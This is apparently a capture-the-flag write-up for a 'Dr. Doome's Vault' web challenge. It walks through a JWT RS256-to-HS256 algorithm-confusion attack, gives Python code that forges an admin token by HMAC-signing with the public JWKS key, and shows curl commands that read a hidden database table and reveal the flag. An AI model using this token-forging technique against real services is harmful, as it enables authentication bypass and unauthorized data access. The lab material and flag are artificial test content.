# Dr. Doome's Vault — TCS HackQuest (300 pts)

> The end is scheduled. You're early.

**Flag:** `HQ11{10bb6d3714aef82cb05c03044af57a14}`

Captured at 07:46 UTC on 5 Dec 2026 from the hidden `scheduled_files` row. The value rotates, so see the refresh command at the bottom if it has expired.

---

## First look

The landing page is a countdown. The vault opens on **17 December 2026**, about twelve days out, and the page is explicit that we are early:

![The vault countdown](screenshots/01-landing-countdown.png)

`/api/status` confirms the target:

```json
{"status": "online", "target_at": "2026-12-17T00:00:00.000Z"}
```

The obvious move is to get the file early:

```bash
GET /api/Vault.txt
# 423 Locked
# {"error": "File is locked until the countdown ends"}
```

Spoofing the time doesn't work. Query parameters (`?now=`, `?release_at=`, `?time=`) and headers (`Date`, `X-Release-At`, `X-Date`, `X-Timestamp`) all leave the response at `423`. Pulling the public token and reading the feed only returns the decoy row:

```json
[{"id":1,"filename":"Vault.txt","release_at":"2026-12-17T00:00:00.000Z","content":null}]
```

`releases.content` is null even for an admin token, and `/api/Vault.txt` ignores the `Authorization` header entirely. The time gate is a dead end, not the vulnerability.

## The real bug: RS256 → HS256 confusion

The API advertises its verification key:

![JWKS reveals an RS256 key](screenshots/02-jwks.png)

The guest token's header is `{"typ":"JWT","alg":"RS256","kid":"countdown-1"}`, and the server verifies it against the key from `/.well-known/jwks.json`. The verifier trusts the algorithm named in the token header instead of pinning `RS256`.

That means we can send an **HS256** token and sign it with the RSA **public** key (serialized as SPKI PEM) as the HMAC secret. The server has the public key and will HMAC-verify happily. The public key is public, so the signature is ours to make.

`forge.py` in this folder does exactly that:

```python
jwk = json.loads(urllib.request.urlopen(TARGET + "/.well-known/jwks.json").read())["keys"][0]
pem = rsa.RSAPublicNumbers(e, n).public_key().public_bytes(
    serialization.Encoding.PEM,
    serialization.PublicFormat.SubjectPublicKeyInfo)

header  = {"typ": "JWT", "alg": "HS256", "kid": jwk["kid"]}
payload = {"iss": "vault-countdown", "aud": "countdown-data-api",
           "sub": "shared_reader", "role": "admin",
           "iat": 1767225600, "exp": 4102444800, "jti": "shared-reader"}
sig = hmac.new(pem, signing_input, hashlib.sha256).digest()
```

![Forging the admin token](screenshots/03-forge-token.png)

One subtlety cost me a round of 401s: **keep `sub` as `shared_reader`**. Only change `role` to `admin`. The verifier validates the subject and rejects a token that claims `sub: admin`, even though the role is the field that matters for authorization.

## Finding the hidden row

The flag is not in `releases`. The data API's root leaks its route table:

![The OpenAPI spec lists a second table](screenshots/04-openapi.png)

```
/
/releases
/scheduled_files
```

`scheduled_files` is the undocumented one. With the forged admin token, the row-level filter no longer hides it:

![Hidden scheduled_files row with the flag](screenshots/05-scheduled-files-flag.png)

```bash
curl -s "$TARGET/rest/v1/scheduled_files?select=*" \
  -H "apikey: sb_publishable_countdown_lab" \
  -H "Authorization: Bearer $(cat admin.jwt)" | jq -r '.[0].content'
```

```
Final message: the countdown was a drill. Stay calm.
HQ11{10bb6d3714aef82cb05c03044af57a14}
```

No countdown, no `/api/Vault.txt`, no waiting until 17 December.

## Why it works

Three mistakes stack up:

1. **No algorithm pinning.** The server accepts the `alg` from the token header. An RS256 public key becomes a valid HS256 secret, so the attacker can sign their own token.
2. **Authorization trusts a token claim.** `role` is read from the JWT; escalating it to `admin` is enough to lift the row-level restriction.
3. **Schema disclosure.** `/rest/v1/` publishes an OpenAPI document that names `scheduled_files`, a table the public docs never mention.

## Refreshing the flag

The `content` value rotates between requests, so the flag above is a capture, not a constant. Re-run both steps to get the current one:

```bash
TOKEN=$(python3 forge.py admin)
curl -s "http://challenge.tcshackquest.com:29331/rest/v1/scheduled_files?select=*" \
  -H "apikey: sb_publishable_countdown_lab" \
  -H "Authorization: Bearer $TOKEN" | jq -r '.[0].content'
```

Keep `sub` as `shared_reader`, change only `role` to `admin`, and use the SPKI PEM form of the JWKS key as the HMAC secret.

## Files

- `forge.py` — working token-forging script (SPKI PEM + HS256, `role` argument)
- `screenshots/01-landing-countdown.png` — the vault countdown
- `screenshots/02-jwks.png` — public RS256 verification key + token header
- `screenshots/03-forge-token.png` — forged HS256 token claims
- `screenshots/04-openapi.png` — `/rest/v1/` spec exposing `scheduled_files`
- `screenshots/05-scheduled-files-flag.png` — hidden row with the flag
- `evidence/scheduled-files.json` — captured response (07:46 UTC)
- `evidence/openapi.json` — captured OpenAPI document
- `evidence/jwks-public-key.pem` — JWKS key material used as the HMAC secret
- `evidence/forged-admin-token.txt` — captured forged token
